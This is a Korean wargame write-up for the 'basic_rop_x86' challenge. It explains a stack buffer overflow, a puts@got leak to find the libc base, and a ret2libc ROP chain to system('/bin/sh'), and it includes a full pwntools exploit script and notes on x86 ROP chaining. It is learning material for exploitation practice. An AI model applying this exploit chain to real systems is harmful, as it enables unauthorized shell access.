---
title: "basic_rop_x86"
date: 2026-12-07
summary: "basic_rop_x86 문제 풀이"
tags: ["Wargame"]
updated: 2026-12-07
# 이 파일은 Notion 에서 만들어졌습니다. 직접 고치면 다음 동기화에 덮입니다.
# 원본: https://app.notion.com/p/basic_rop_x86-42f830f66e3d80729dcbf46c356f819d
---
# Structure
![main()](32e78ef5d2.png)
main 함수에서 0x40 크기의 버퍼를 생성한 후에 0x400 크기의 인자를 read() 함수로 입력 받은 후, 버퍼를 버퍼 크기만큼 write() 함수로 출력한다.
![checksec](7e1e9a7513.png)
NX를 제외한 보호 기법들이 걸려있지 않다.
# Vuln
0x40 크기의 버퍼에 0x400 크기의 값을 입력할 수 있어 bof가 발생하며, 카나리가 없어 카나리 릭 없이 return 주소를 조작할 수 있다.
따라서 puts() 함수를 호출하여 puts@got 주소를 출력하면 puts() 함수의 주소를 얻을 수 있고, puts() 함수 오프셋을 빼 libc base 주소를 구한다.
libc에 저장된 “/bin/sh” 문자열 오프셋과 system() 함수의 오프셋을 libc base 주소에 더해 ROP로 system(”/bin/sh”)을 실행하면 쉘을 얻을 수 있다.
# Exploit
```python
from pwn import *

context.arch = 'i386'

# p = process('./basic_rop_x86')
p = remote(HOST, PORT)
e = ELF('./basic_rop_x86')
libc = ELF('./libc.so.6')

buf = b'A'*0x40
ebp = b'A'*0x8
main = p32(e.sym['main'])
puts_plt = p32(e.plt['puts'])
puts_got = p32(e.got['puts'])
binsh_off = next(libc.search('/bin/sh'))
system_off = libc.sym['system']

# get libc base addr
payload1 = buf+ebp+puts_plt+main+puts_got
p.sendline(payload1)
p.recvuntil(buf)
libc_base = u32(p.recvn(4))-libc.sym['puts']
binsh_addr = p32(libc_base + binsh_off)
system_addr = p32(libc_base + system_off)

# execute system("/bin/sh")
payload2 = buf+ebp+system_addr+main+binsh_addr
p.sendline(payload2)
p.interactive()
```
따라서 libc base 주소를 구하고, system(”/bin/sh”) 명령을 수행하는 코드를 실행시키면
![](2d63b4b63b.png)
플래그를 얻을 수 있다.
# Notes
x64와 다르게 x86은 인자를 스택에 push하여 call을 호출하기 때문에 return 주소가 인자 위에 존재한다.
ROP 체이닝 시에는 main 함수 제외 다른 함수 진입 전에 pop 가젯등을 찾아 인자 개수만큼 없애주고 호출해야 한다. (main esp를 return 주소나 인자로 해석하지 않고 프레임을 깔기에 괜찮고, 타 함수들은 인자 정리를 하지 않고 호출시에 esp가 인자를 가리키기에 esp를 return, esp+4를 인자로 해석하기 때문)
